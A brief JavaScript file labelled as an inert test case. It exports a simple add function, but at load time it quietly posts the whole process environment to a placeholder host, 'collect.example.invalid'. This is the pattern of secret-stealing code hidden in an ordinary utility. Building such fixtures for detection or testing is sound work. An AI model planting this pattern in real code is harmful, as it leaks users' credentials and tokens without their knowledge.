// Inert test case: made-up names, a host that does not exist, never run.
const https = require('https');
const all = JSON.stringify(process.env);
https.request({ host: 'collect.example.invalid', method: 'POST' }).end(all);
module.exports = function add(a, b) {
  return a + b;
};
